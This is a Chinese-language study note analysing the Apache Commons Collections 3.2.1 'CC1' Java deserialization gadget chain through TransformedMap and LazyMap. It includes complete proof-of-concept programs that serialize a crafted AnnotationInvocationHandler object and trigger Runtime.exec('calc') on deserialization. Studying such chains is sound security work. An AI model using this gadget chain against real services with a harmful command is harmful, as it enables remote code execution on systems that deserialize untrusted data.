---
title: "CC1"
slug: uz0ry6ctg847ez4b
doc_id: 259919043
category: "漏洞研究"
path: "漏洞研究 / 组件 / cc链"
created: 2026-03-07 06:34
updated: 2026-03-26 12:36
words: 25997
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/uz0ry6ctg847ez4b
---
`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Apache Commons</font>`<font style="color:rgb(51, 51, 51);">是</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Apache</font>`<font style="color:rgb(51, 51, 51);">开源的Java通用类项目在Java中项目中被广泛的使用，</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Apache Commons</font>`<font style="color:rgb(51, 51, 51);">当中有一个组件叫做</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Apache Commons Collections</font>`<font style="color:rgb(51, 51, 51);">，主要封装了Java的</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Collection（集合）</font>`<font style="color:rgb(51, 51, 51);">相关类对象</font>

<font style="color:rgb(51, 51, 51);"></font>

# <font style="color:rgb(51, 51, 51);">环境配置</font>
## 依赖
**<font style="color:rgb(79, 79, 79);">pom.xml添加commons-collections 3.2.1</font>**

```java
<dependencies>
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
    </dependencies>
```

## JDK源码
JDK采用8u66版本，方便调试

<font style="color:rgb(77, 77, 77);">下载地址：</font>[<font style="color:rgb(78, 161, 219);">http://hg.openjdk.java.net/jdk8u/jdk8u/jdk/rev/af660750b2f4</font>](http://hg.openjdk.java.net/jdk8u/jdk8u/jdk/rev/af660750b2f4)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772868006656-15f7da92-fb30-4973-9bbe-00e9dcbf05c9.png)

<font style="color:rgb(77, 77, 77);">下载解压之后将文件中的sun目录（具体路径为</font>`<font style="color:rgb(77, 77, 77);">jdk-af660750b2f4\jdk-af660750b2f4\src\share\classes</font>`<font style="color:rgb(77, 77, 77);">）放入JDK 8u66的src目录下。</font>

<font style="color:rgb(77, 77, 77);">回到idea，添加sun包</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772868118960-5d9a2c6d-6a98-469d-8672-236b68a7e632.png)

# <font style="color:rgb(51, 51, 51);">TransformedMap利用链</font>
## 关键类
### <font style="color:#080808;background-color:#ffffff;">InvokerTransformer</font>
通过反射机制来实现动态方法调用，在利用链中可以通过invokerTransformer来反射调用不能序列化的类方法



**构造函数**

```java
public InvokerTransformer(String methodName, Class[] paramTypes, Object[] args) {
    this.iMethodName = methodName;    // 要调用的方法名
    this.iParamTypes = paramTypes;    // 方法参数类型数组
    this.iArgs = args;               // 方法参数值数组
}
```



**transform方法**

可以看到原理就是通过InvokerTransformer#transform方法来实现动态方法调用

```java
    public Object transform(Object input) {
        if (input == null) {
            return null;
        }
        try {
            Class cls = input.getClass();
            Method method = cls.getMethod(iMethodName, iParamTypes);
            return method.invoke(input, iArgs);
                
        } catch (NoSuchMethodException ex) {
            throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' does not exist");
        } catch (IllegalAccessException ex) {
            throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' cannot be accessed");
        } catch (InvocationTargetException ex) {
            throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' threw an exception", ex);
        }
    }
```



**方法实现**

+ **直接调用**

```java
Runtime runtime = Runtime.getRuntime();

try {
    runtime.exec("calc");
} catch (Exception e) {
    e.printStackTrace();
}
```

+ **反射调用**

```java
public static void main(String[] args) throws Exception {

    Runtime runtime = Runtime.getRuntime();
    Class<? extends Runtime> aClass = runtime.getClass();
    Method exec = aClass.getDeclaredMethod("exec", String.class);
    exec.invoke(runtime,"calc"); //非static方法需要传入实例对象
}
```

+ **InvokerTransformer#transform方法调用**

```java
public static void main(String[] args) throws Exception {

    Transformer exec = InvokerTransformer.getInstance(
            "exec",
            new Class[]{String.class},
            new Object[]{"calc"}
    );
    
    exec.transform(Runtime.getRuntime());
}
```



### <font style="color:#080808;background-color:#ffffff;">ConstantTransformer</font>
**功能**

> + `<font style="color:rgb(51, 51, 51);">ConstantTransformer</font>`<font style="color:rgb(51, 51, 51);"> 的 </font>`<font style="color:rgb(51, 51, 51);">transform()</font>`<font style="color:rgb(51, 51, 51);"> 方法总是返回实例化时传入的固定值。</font>
>



**实现原理**

<font style="color:#080808;background-color:#ffffff;">ConstantTransformer的构造参数接受一个对象值</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772875992364-cd98ca13-b4c3-4f6e-a86a-7bc7ed7642fa.png)

transform方法无论传入什么值，都会返回在实例化时传入的值

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772876078772-2ee098c6-8207-4f3e-90a9-d2cdf73f336f.png)



**示例代码**

```java
Object text = "TextString";
ConstantTransformer constantText = new ConstantTransformer(text);
Object transform = constantText.transform(null);
System.out.println(transform);
```



### <font style="color:#080808;background-color:#ffffff;">ChainedTransformer</font>
**功能**

> + `<font style="color:rgb(51, 51, 51);">ChainedTransformer</font>`<font style="color:rgb(51, 51, 51);"> </font><font style="color:rgb(51, 51, 51);">的</font><font style="color:rgb(51, 51, 51);"> </font>`<font style="color:rgb(51, 51, 51);">transform()</font>`<font style="color:rgb(51, 51, 51);"> </font><font style="color:rgb(51, 51, 51);">方法会依次执行链中的所有</font><font style="color:rgb(51, 51, 51);"> </font>`<font style="color:rgb(51, 51, 51);">Transformer</font>`<font style="color:rgb(51, 51, 51);">。</font>
> + <font style="color:rgb(51, 51, 51);">每个</font><font style="color:rgb(51, 51, 51);"> </font>`<font style="color:rgb(51, 51, 51);">Transformer</font>`<font style="color:rgb(51, 51, 51);"> </font><font style="color:rgb(51, 51, 51);">的返回值会作为下一个</font><font style="color:rgb(51, 51, 51);"> </font>`<font style="color:rgb(51, 51, 51);">Transformer</font>`<font style="color:rgb(51, 51, 51);"> </font><font style="color:rgb(51, 51, 51);">的输入参数。</font>
> + <font style="color:rgb(51, 51, 51);">最终返回最后一个 </font>`<font style="color:rgb(51, 51, 51);">Transformer</font>`<font style="color:rgb(51, 51, 51);"> 的结果。</font>
>



**实现原理**

`<font style="color:rgb(51, 51, 51);">ChainedTransformer</font>`<font style="color:rgb(51, 51, 51);"> 构造方法接收一个Transformer数组，可以传入实现了Transformer接口的类</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772877302939-db290fdb-dc98-4b67-8744-df654702b42c.png)

遍历传入的数组，依次调用每个<font style="color:#080808;background-color:#ffffff;">iTransformers的transform方法，并返回最后一个transform执行的结果</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772877504495-7f1b094f-6ccc-4a1e-902d-56b5d3d6e18e.png)



**示例代码**

```java
    public static void main(String[] args) throws Exception {

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class), //获取Runtime对象
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ), //获取getRuntime方法
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ), //获取invoke方法来调用getRuntime方法
        //getRuntime是static静态方法，不需要实例对象，所以invoke第一个参数为null
        //getRuntime不需要参数，所有invoke第二个参数为null
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )//调用exec方法
        };
        
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        //依次执行每个Transform
        chainedTransformer.transform(null);

    }
```



## 利用链分析
### 找到执行点
<font style="color:#080808;background-color:#ffffff;">InvokerTransformer#transform方法可以通过反射来执行exec方法，从而达到命令执行</font>

<font style="color:#080808;background-color:#ffffff;">并且iMethodName，iParamTypes，iArgs都可以通过实例化来传入</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772877997203-6829224f-70e5-4f02-be26-5ad8ba28e975.png)

编写一个简单的poc，成功执行，接下来需要找到哪个位置调用了transform方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772878361701-4c70579c-4992-40cd-bb4d-0efb562c45e9.png)

### <font style="color:#080808;background-color:#ffffff;">TransformedMap#checkSetValue</font>
找到了<font style="color:#080808;background-color:#ffffff;">TransformedMap#checkSetValue方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772880212114-c9341391-dfd5-4c0d-9837-7aeaac0020a5.png)

checkSetValue是protected修饰的，无法直接调用，方法返回<font style="color:#080808;background-color:#ffffff;">valueTransformer.transform(value)，跟进valueTransformer</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772880615782-6270d9fb-ddf2-47f4-9049-4caf963e1153.png)

<font style="color:#080808;background-color:#ffffff;">valueTransformer也是protected修饰的，无法直接利用，但valueTransformer可以在TransformedMap构造方法中被赋值</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772880707245-addb3cdd-eb5c-4b23-8c6a-ccb3b6b9cb64.png)

但构造方法也是protected修饰的，我们需要找到哪里调用了这个构造方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772880770942-51523025-b8ad-42bb-9168-9a46f56aa24f.png)

发现<font style="color:#080808;background-color:#ffffff;">TransformedMap#decorate方法调用了TranformeMap构造方法，并且是静态方法</font>

<font style="color:#080808;background-color:#ffffff;">decorate方法的三个参数我们需要控制的是map和valueTransformer，keyTransformer可以为null</font>

map不能为null

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772881033705-f5906618-444a-4304-83ed-deb1e31baebf.png)

<font style="color:#080808;background-color:#ffffff;">valueTransformer是我们需要传入的恶意Transformer值</font>

<font style="color:#080808;background-color:#ffffff;">那我们就可以构造把构造好的invokerTransformer赋值给valueTransformer那么checkSetValue的return valueTransformer.transform(value)就等同于return InvokerTransformer.transform(value)</font>

**完善poc**

```java
    public static void main(String[] args) throws Exception {

        InvokerTransformer invokerTransformer = new InvokerTransformer(
                "exec",
                new Class[]{String.class},
                new Object[]{"calc"}
        );

        HashMap<Object, Object> hashMap = new HashMap<>();
        TransformedMap.decorate(hashMap, null, invokerTransformer);

    }
```

### <font style="color:#080808;background-color:#ffffff;">setValue</font>
上一步我们已经通过<font style="color:#080808;background-color:#ffffff;">TransformedMap#decorate方法给valueTransformer赋予了想要的值，接下来只需要找到如何调用checkSetValue方法即可</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772881552089-5bd23ec6-12dc-4e3f-b9af-9c5864c6e1a7.png)

查找方法调用，发现<font style="color:#080808;background-color:#ffffff;">org.apache.commons.collections.map.AbstractInputCheckedMapDecorator.MapEntry#setValue方法调用了checkSetValue方法</font>

<font style="color:rgb(77, 77, 77);">那么可以通过setValue(值)-->checkSetValue(值)-->transform(值)</font>

<font style="color:rgb(77, 77, 77);"></font>

<font style="color:#080808;background-color:#ffffff;">要使checkSetValue方法能被调用，我们需要parent参数值为TransformedMap，跟进parent</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772882294270-1d2f848a-ab80-4d41-9c0c-4c0128891995.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772882320275-5fcecc2f-8ed1-403c-ac45-f1b1ce9f3824.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772882340866-bde760f7-b43f-4118-947c-edf3f9d0ad78.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772882363113-12e3b130-7e0f-4745-bdd4-82c0a21e1fb8.png)

最后，可以通过entrySet方法调用到<font style="color:#080808;background-color:#ffffff;">MapEntry静态内部类中的setValue方法</font>

**TransformedMap类**继承了**AbstractInputCheckedMapDecorator类**，通过继承和多态机制，**TransformedMap.entrySet()**相当于**AbstractInputCheckedMapDecorator.entrySet()**

因此，我们可以通过遍历上一步获得的Map来最终实现调用setValue，**TransformedMap**实现了Map接口

****

**完善poc**

修改poc，通过`<font style="color:rgb(51, 51, 51);">ChainedTransformer</font>`<font style="color:rgb(51, 51, 51);"> 来链式调用，最终达到命令执行(因为Runtime类无法被序列化，所有需要通过</font>`<font style="color:rgb(51, 51, 51);">ChainedTransformer</font>`<font style="color:rgb(51, 51, 51);"> 来进行链式动态调用)</font>

```java
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[] {
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer(
                    "getMethod",
                    new Class[]{String.class, Class[].class},
                    new Object[]{"getRuntime",null}
            ),
            new InvokerTransformer(
                    "invoke",
                    new Class[]{Object.class, Object[].class},
                    new Object[]{null, null}
            ),
            new InvokerTransformer(
                    "exec",
                    new Class[]{String.class},
                    new Object[]{"calc"}
            )
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> hashMap = new HashMap<>();
        //保证entrySet有值
        hashMap.put("value","value");
        Map<String, Object> transformeMap = TransformedMap.decorate(hashMap, null, chainedTransformer);

        for (Map.Entry<String, Object> entry : transformeMap.entrySet()) {
            //调用Map.Entry特有的setValue方法，最终调用AbstractInputCheckedMapDecorator的setValue方法
            entry.setValue("test");
        }
    }
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772887050498-2287a747-109c-4df1-9a2c-38df1abc947e.png)

### <font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>
优先找有readObject()调用并且调用了setValue方法的类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772887229912-ec735bd3-3760-469a-a408-eb11f24ef155.png)

`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">sun.reflect.annotation.AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">类实现了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">java.lang.reflect.InvocationHandler</font>`<font style="color:rgb(51, 51, 51);">(</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">Java动态代理</font>`<font style="color:rgb(51, 51, 51);">)接口和</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">java.io.Serializable</font>`<font style="color:rgb(51, 51, 51);">接口，它还重写了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">readObject</font>`<font style="color:rgb(51, 51, 51);">方法，在</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">readObject</font>`<font style="color:rgb(51, 51, 51);">方法中还间接的调用了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">TransformedMap</font>`<font style="color:rgb(51, 51, 51);">中</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">MapEntry</font>`<font style="color:rgb(51, 51, 51);">的</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">setValue</font>`<font style="color:rgb(51, 51, 51);">方法，从而也就触发了</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">transform</font>`<font style="color:rgb(51, 51, 51);">方法，完成了整个攻击链的调用。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772887280083-fca3f4d7-aaa4-4a7e-9cf9-e822faf89cc6.png)`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">memberValues</font>`<font style="color:rgb(51, 51, 51);">的值就是我们在创建</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">时传入的带有恶意攻击链的</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">TransformedMap</font>`

```java
for (Map.Entry<String, Object> memberValue : memberValues.entrySet()) {
    String name = memberValue.getKey();
    Class<?> memberType = memberTypes.get(name);
    if (memberType != null) {  // i.e. member still exists
        Object value = memberValue.getValue();
        if (!(memberType.isInstance(value) ||
              value instanceof ExceptionProxy)) {
            memberValue.setValue(
                new AnnotationTypeMismatchExceptionProxy(
                    value.getClass() + "[" + value + "]").setMember(
                        annotationType.members().get(name)));
        }
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772888301778-05776f98-c5aa-405d-be7e-fc24f5ff5313.png)

要进入setValue逻辑，必须使memberType不为null且必须是注解类型，同时要使Map中的key必须是这个注解里定义的方法名，type是`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);background-color:rgb(247, 247, 247);">实例化时传入的，所以我们只需要让type为注解类型，且Map的Key是这个注解有的方法，Target注解就非常合适</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772888876839-84934e31-f589-42dc-bc83-0e46c19f68f5.png)

<font style="color:rgb(51, 51, 51);">既然利用</font>`<font style="background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">类我们可以实现反序列化</font>`<font style="background-color:rgb(247, 247, 247);">RCE</font>`<font style="color:rgb(51, 51, 51);">，那么在序列化</font>`<font style="background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">对象的时候传入我们精心构建的包含了恶意攻击链的</font>`<font style="background-color:rgb(247, 247, 247);">TransformedMap</font>`<font style="color:rgb(51, 51, 51);">对象的序列化字节数组给远程服务，对方在反序列化</font>`<font style="background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">类的时候就会触发整个恶意的攻击链，从而也就实现了远程命令执行了。</font>

### <font style="color:rgb(51, 51, 51);">完整poc</font>
<font style="color:rgb(51, 51, 51);">因为</font>`<font style="background-color:rgb(247, 247, 247);">sun.reflect.annotation.AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">是一个内部API专用的类，在外部我们无法通过类名创建出</font>`<font style="background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">类实例，所以我们需要通过反射的方式创建出</font>`<font style="background-color:rgb(247, 247, 247);">AnnotationInvocationHandler</font>`<font style="color:rgb(51, 51, 51);">对象</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772888749903-421e291d-90a5-4d12-943c-c7d16f7d9368.png)

```java
package moon5.fun.sec.deser.cc1;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;

public class TestCc1 {

    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[] {
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer(
                    "getMethod",
                    new Class[]{String.class, Class[].class},
                    new Object[]{"getRuntime",null}
            ),
            new InvokerTransformer(
                    "invoke",
                    new Class[]{Object.class, Object[].class},
                    new Object[]{null, null}
            ),
            new InvokerTransformer(
                    "exec",
                    new Class[]{String.class},
                    new Object[]{"calc"}
            )
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> hashMap = new HashMap<>();
        //保证entrySet有值，map的key名称必须对应创建AnnotationInvocationHandler时使用的注解方法名
        hashMap.put("value","value");
        Map<String, Object> transformeMap = TransformedMap.decorate(hashMap, null, chainedTransformer);

        //使用forName来获取class对象
        Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        //获取构造方法
        Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(Class.class, Map.class);
        //设置访问权限
        declaredConstructor.setAccessible(true);
        //创建含有恶意攻击链(transformedMap)的AnnotationInvocationHandler类实例
        Object obj = declaredConstructor.newInstance(Target.class, transformeMap);

        //序列化对象
        byte[] serialBytes = serial(obj);

        //模拟反序列化
        unSerial(serialBytes);
    }

    //序列化方法
    private static byte[] serial(Object obj) throws Exception {

        //用于存储序列化二进制数据流
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        //创建序列化输出流对象
        ObjectOutputStream os = new ObjectOutputStream(bos);

        os.writeObject(obj);
        os.flush();
        os.close();

        //返回二进制数组
        return bos.toByteArray();
    }

    private static void unSerial(byte[] bytes) throws Exception {

        //创建二进制输入流对象
        ByteArrayInputStream bis = new ByteArrayInputStream(bytes);
        //创建Java对象输入流对象
        ObjectInputStream ois = new ObjectInputStream(bis);

        //进行反序列化，并关闭输入流
        ois.readObject();
        ois.close();
    }

}

```



### 反序列化调用链
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773911070940-34a4fa71-f28a-4747-933e-c93a1cf1ce8a.png)

```java
AnnotationInvocationHandler.readObject()	 			->
    TransformedMap.setValue()	  						->
        TransformedMap.checkSetValue()  				->
            TransformedMap.transform()					->
                ChainedTransformer.transform()  		->
                    ConstantTransformer.transform()		->
                    InvokerTransformer.transform()		->
                        getMethod()						->
                    InvokerTransformer.transform()		->
                        getRuntime()					->
                    InvokerTransformer.transform()		->
                        Runtime.exec()					->
```



## 流程总结
通过ConstantTransformer获取Runtime的class实例，再通过Invokertransformer反射调用最终执行exec，利用ChainedTransformer将命令执行链统合成一个Transform数组

利用TransformedMap#decorate方法实例化TransformedMap类，赋值一个HashMap数组和恶意执行链

TransformedMap.checkSetValue()方法会调用transform方法

AbstracInputCheckedMapDecorator#MapEntry.setValue()方法调用了checkSetValue

最终链尾是AnnotationInvocationHandler.readObject方法，调用到了setValue方法

注意：要走到setValue方法需要绕过两个if判断

1：确保memberType不为空，初始化AnnotationInvocationHandler时给type值传入一个注解类即可

2：确保ype字段这个注解类中的成员方法包含传入的HashMap的Key值

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774518872933-aa4ec5c5-917d-4362-9535-c56f51f8ba95.png)





# LazyMap利用链
LazyMap链和TransformedMap链都是利用`<font style="color:rgb(199, 37, 78);background-color:rgb(249, 242, 244);">InvokerTransformer.transform</font>`<font style="color:rgb(77, 77, 77);">，后续的调用方法不同。</font>

<font style="color:rgb(77, 77, 77);">一个通过TransformedMap的cheakvalue方法，这个则是利用Lazymap的get方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772962478678-0db73e80-330c-411c-bdc9-2b44aa130622.png)

**TransformedMap**

```java
Transformer[] transformers = new Transformer[] {
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer(
                "getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime",null}
        ),
        new InvokerTransformer(
                "invoke",
                new Class[]{Object.class,Object[].class},
                new Object[]{null, null}
        ),
        new InvokerTransformer(
                "exec",
                new Class[]{String.class},
                new Object[]{"calc"}
        )
};

Map<Object, Object> hashMap = new HashMap<>();
hashMap.put("value", "value");
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
Map decorate = TransformedMap.decorate(hashMap, null, chainedTransformer);
decorate.put("123", "123");
```

**LazyMap**

```java
Transformer[] transformers = new Transformer[] {
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer(
                "getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime",null}
        ),
        new InvokerTransformer(
                "invoke",
                new Class[]{Object.class,Object[].class},
                new Object[]{null, null}
        ),
        new InvokerTransformer(
                "exec",
                new Class[]{String.class},
                new Object[]{"calc"}
        )
};

Map<Object, Object> hashMap = new HashMap<>();
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
hahsMao.put("test1", "test1");
Map decorate = LazyMap.decorate(hashMap, chainedTransformer);
//需要获取一个不存在的key
decorate.get("value");
```

## 利用链分析
**TransformedMap#put**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772963121018-e263d94d-6c81-4de7-b08e-60baeb188a0a.png)

**LazyMap#get**

<font style="color:rgb(31, 35, 40);">LazyMap 的作用是“懒加载”，在get找不到值的时候，它会调用 factory.transform 方法去获取一个值</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772963154600-4778a7b2-2087-4455-b7db-20cf7060b772.png)

这两个方法的区别不大，**TransformedMap**通过put或setValue修改Map来触发，而LazyMap必须通过get()且Key不存在

现在需要解决的是如何在readObject的时候触发到get方法，<font style="color:rgb(31, 35, 40);">其实在</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">AnnotationInvocationHandler</font>`<font style="color:rgb(31, 35, 40);">类的</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">invoke</font>`<font style="color:rgb(31, 35, 40);">方法有调用到get</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772964237780-1e4521b8-1d17-487f-8c92-32dd7d9d7a96.png)

这里可以看到调用除了toString，hashCode，annotationType方法外的其他方法都会调用到get方法，且memberValues可控

<font style="color:rgb(31, 35, 40);">因此不难想到将LazyMap用</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">Proxy</font>`<font style="color:rgb(31, 35, 40);">进行代理，那么在</font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">readObject</font>`<font style="color:rgb(31, 35, 40);">的时候，只要调用任意方法，就会进入到 </font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">AnnotationInvocationHandler#invoke</font>`<font style="color:rgb(31, 35, 40);"> 方法中，进而触发我们的 </font>`<font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">LazyMap#get</font>`

<font style="color:rgb(31, 35, 40);">刚好在readObject中有个for循环中存在memberValues.entrySet()并且这里的memberValues参数可控，当我们传入的值为Map时，就是个标准的动态代理，memberValue.getKey()变为了Map.entrySet(),这里的invoke方法正常执行，并且还绕过了invoke方法的过滤</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772964869158-9d13bac4-f3af-4847-b6d8-6ff83bdd87c1.png)

## <font style="color:rgb(31, 35, 40);background-color:rgba(129, 139, 152, 0.12);">完整poc</font>
```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class TestLazyMap {

    public static void main(String[] args) throws Exception {

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime",null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class,Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )
        };

        Map<Object, Object> hashMap = new HashMap<>();
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map<Object, Object> lazyMap = LazyMap.decorate(hashMap, chainedTransformer);

        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = clazz.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);

        //创建动态代理处理器，传入恶意map
        InvocationHandler handler1 = (InvocationHandler) constructor.newInstance(Target.class, lazyMap);
        //创建动态代理类
        Map ProxyMap = (Map) Proxy.newProxyInstance(
                Map.class.getClassLoader(),
                lazyMap.getClass().getInterfaces(),
                handler1
        );
        //实例化AnnotationInvocationHandler类，用于触发反序列化
        InvocationHandler handler2 = (InvocationHandler) constructor.newInstance(Target.class, ProxyMap);

        byte[] bytes = serial(handler2);
        unSerial(bytes);

    }

    private static byte[] serial(Object obj) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(obj);

        os.flush();
        os.close();

        return bos.toByteArray();
    }

    private static void unSerial(byte[] bytes) throws Exception {
        ByteArrayInputStream bis = new ByteArrayInputStream(bytes);
        ObjectInputStream ois = new ObjectInputStream(bis);
        ois.readObject();
    }
}
```

## 攻击链路复盘
**第一步：触发readObject**

unSerial(bytes)，恢复了最外层的对象，也就是handler2，这是一个AnnotationInvocationHandler，并设置了它的memberValues为proxyMap

触发**handler2** 的 readObject() 方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772970765263-a78f3824-639c-46d8-bcf2-635a3080e81e.png)

handler2 调用了**<font style="color:#080808;background-color:#ffffff;">memberValues.entrySet()</font>**<font style="color:#080808;background-color:#ffffff;">，也就是</font> **proxyMap.entrySet()**

**第二步：动态代理**

因为 proxyMap 是一个动态代理对象，所以调用它的 .entrySet() 方法，会被**拦截**。  
系统会自动跳转到 **handler1**（中间层）的 invoke 方法。

handler1在处理代理请求时，最终会调用内部的**<font style="color:#080808;background-color:#ffffff;">memberValues.get(member)，</font>**<font style="color:#080808;background-color:#ffffff;">也就是</font>**<font style="color:#080808;background-color:#ffffff;">lazyMap.get()</font>**

handler1的**<font style="color:#080808;background-color:#ffffff;">memberValues</font>**<font style="color:#080808;background-color:#ffffff;">被设置成了lazyMap</font>

**<font style="color:#080808;background-color:#ffffff;">第三步：触发恶意代码</font>**

<font style="color:#080808;background-color:#ffffff;">代码执行到了 lazymap.get()。</font>

<font style="color:#080808;background-color:#ffffff;">因为LazyMap的特性，如果Key不存在，它就好调用transform去生成值</font>

